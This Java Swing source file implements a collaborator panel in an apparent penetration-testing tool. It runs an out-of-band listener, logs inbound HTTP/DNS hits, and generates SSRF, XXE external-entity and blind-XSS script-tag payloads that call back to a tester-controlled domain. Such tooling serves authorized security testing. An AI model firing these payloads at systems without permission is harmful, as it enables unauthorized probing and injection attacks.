package com.ironsuite.ui.panels;

import com.ironsuite.core.collaborator.CollaboratorServer;
import com.ironsuite.core.collaborator.CollaboratorServer.CollaboratorListener;
import com.ironsuite.core.collaborator.CollaboratorServer.InteractionRecord;
import com.ironsuite.ui.Theme;

import javax.swing.*;
import javax.swing.table.DefaultTableModel;
import java.awt.*;
import java.awt.datatransfer.StringSelection;
import java.io.IOException;
import java.nio.charset.StandardCharsets;
import java.time.ZoneId;
import java.time.format.DateTimeFormatter;
import java.util.ArrayList;
import java.util.List;
import java.util.concurrent.atomic.AtomicInteger;

/**
 * Collaborator out-of-band (OOB) interaction server panel.
 *
 * <p>Start/Stop drives the process-wide {@link CollaboratorServer} on the configured port; a live
 * {@link CollaboratorListener} streams each inbound HTTP/DNS interaction into the table on the EDT.
 * The payload buttons register a fresh subdomain with the server before copying the payload, so an
 * inbound hit correlates back to the payload that triggered it.
 */
public class CollaboratorPanel extends JPanel {

    private static final DateTimeFormatter TIME =
            DateTimeFormatter.ofPattern("HH:mm:ss").withZone(ZoneId.systemDefault());

    final JTextField domainField, portField;
    final JToggleButton startBtn;
    final JButton genSsrf, genXxe, genXss;
    private final DefaultTableModel tableModel;
    final JTable table;
    private final JTextArea detailArea;

    private final AtomicInteger rowCounter = new AtomicInteger();
    private final List<InteractionRecord> records = new ArrayList<>(); // EDT-only
    private CollaboratorListener liveListener;

    public CollaboratorPanel() {
        setLayout(new BorderLayout(0, 4));
        setBackground(Theme.BG_DARK);

        // Top controls
        JPanel top = new JPanel(new FlowLayout(FlowLayout.LEFT, 6, 6));
        top.setBackground(Theme.BG_PANEL);
        top.add(Theme.createHeaderLabel("🔗 Collaborator"));
        top.add(label("Domain:")); domainField = field("collab.ironsuite.local", 18); top.add(domainField);
        top.add(label("Port:")); portField = field("9090", 5); top.add(portField);
        startBtn = new JToggleButton("Start Server");
        startBtn.setFont(Theme.getBoldFont(13));
        startBtn.setForeground(Theme.SUCCESS);
        startBtn.addActionListener(e -> toggleServer());
        top.add(startBtn);
        genSsrf = Theme.createStyledButton("SSRF Payload");
        genSsrf.addActionListener(e -> copyPayload("ssrf"));
        top.add(genSsrf);
        genXxe = Theme.createStyledButton("XXE Payload");
        genXxe.addActionListener(e -> copyPayload("xxe"));
        top.add(genXxe);
        genXss = Theme.createStyledButton("Blind XSS");
        genXss.addActionListener(e -> copyPayload("xss"));
        top.add(genXss);
        add(top, BorderLayout.NORTH);

        // Interactions table
        String[] cols = {"#", "Time", "Type", "Subdomain", "Source IP", "Correlated Payload"};
        tableModel = new DefaultTableModel(cols, 0) { public boolean isCellEditable(int r,int c){return false;} };
        table = new JTable(tableModel);
        table.setBackground(Theme.BG_DARK); table.setForeground(Theme.TEXT_PRIMARY);
        table.setSelectionBackground(Theme.HIGHLIGHT); table.setFont(Theme.getDefaultFont(12)); table.setRowHeight(22);

        detailArea = new JTextArea(6, 0);
        detailArea.setEditable(false); detailArea.setBackground(Theme.BG_PANEL);
        detailArea.setForeground(Theme.TEXT_PRIMARY); detailArea.setFont(Theme.getMonoFont(12));

        table.getSelectionModel().addListSelectionListener(e -> {
            if (e.getValueIsAdjusting()) return;
            int row = table.getSelectedRow();
            if (row >= 0 && row < records.size()) {
                detailArea.setText(new String(records.get(row).rawData(), StandardCharsets.UTF_8));
                detailArea.setCaretPosition(0);
            }
        });

        JSplitPane split = new JSplitPane(JSplitPane.VERTICAL_SPLIT,
                Theme.createStyledScrollPane(table), Theme.createStyledScrollPane(detailArea));
        split.setDividerLocation(350); split.setBackground(Theme.BG_DARK);
        add(split, BorderLayout.CENTER);
    }

    // ── Server lifecycle ────────────────────────────────────────────────

    private void toggleServer() {
        if (startBtn.isSelected()) startServer(); else stopServer();
    }

    /** Package-private for tests: start the shared server bound to the configured port. */
    void startServer() {
        String domain = domainField.getText().trim();
        int port;
        try {
            port = Integer.parseInt(portField.getText().trim());
        } catch (NumberFormatException ex) {
            error("Port must be a number.");
            startBtn.setSelected(false);
            return;
        }
        try {
            CollaboratorServer server = CollaboratorServer.getInstance();
            server.start(port, domain);
            portField.setText(String.valueOf(server.getPort())); // reflect the actual bound port
            liveListener = record -> SwingUtilities.invokeLater(() -> addRow(record));
            server.addListener(liveListener);
            startBtn.setText("Stop Server");
            startBtn.setForeground(Theme.ERROR);
        } catch (IOException | IllegalStateException ex) {
            error("Could not start server: " + ex.getMessage());
            startBtn.setSelected(false);
        }
    }

    /** Package-private for tests: detach the listener and stop the shared server. */
    void stopServer() {
        CollaboratorServer server = CollaboratorServer.getInstance();
        if (liveListener != null) {
            server.removeListener(liveListener);
            liveListener = null;
        }
        server.stop();
        startBtn.setText("Start Server");
        startBtn.setForeground(Theme.SUCCESS);
        startBtn.setSelected(false);
    }

    private void addRow(InteractionRecord r) {
        records.add(r);
        tableModel.addRow(new Object[]{
                rowCounter.incrementAndGet(),
                TIME.format(r.timestamp()),
                r.type(), r.subdomain(), r.sourceIp(), r.correlatedPayloadId()
        });
    }

    // ── Payloads ────────────────────────────────────────────────────────

    private void copyPayload(String type) {
        // Register a subdomain so an inbound hit correlates back to this payload.
        String id = CollaboratorServer.getInstance().generateSubdomain();
        String payload = buildPayload(type, domainField.getText().trim(), portField.getText().trim(), id);
        Toolkit.getDefaultToolkit().getSystemClipboard().setContents(new StringSelection(payload), null);
        JOptionPane.showMessageDialog(this,
                "Copied to clipboard (registered for correlation):\n" + payload,
                "Payload Generated", JOptionPane.INFORMATION_MESSAGE);
    }

    /** Package-private, pure: builds the OOB payload string for a registered subdomain id. */
    static String buildPayload(String type, String domain, String port, String id) {
        String hostBase = id + "." + domain + ":" + port;
        return switch (type) {
            case "ssrf" -> "http://" + hostBase + "/ssrf";
            case "xxe"  -> "<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"http://" + hostBase + "/xxe\">]>";
            case "xss"  -> "<script src=\"http://" + hostBase + "/xss.js\"></script>";
            default     -> "";
        };
    }

    private void error(String msg) {
        JOptionPane.showMessageDialog(this, msg, "Collaborator", JOptionPane.ERROR_MESSAGE);
    }

    private JLabel label(String t) { JLabel l=new JLabel(t); l.setForeground(Theme.TEXT_SECONDARY); l.setFont(Theme.getDefaultFont(12)); return l; }
    private JTextField field(String def, int cols) { JTextField f=new JTextField(def,cols); f.setFont(Theme.getDefaultFont(12)); f.setBackground(Theme.BG_DARK); f.setForeground(Theme.TEXT_PRIMARY); f.setCaretColor(Theme.HIGHLIGHT); return f; }
}
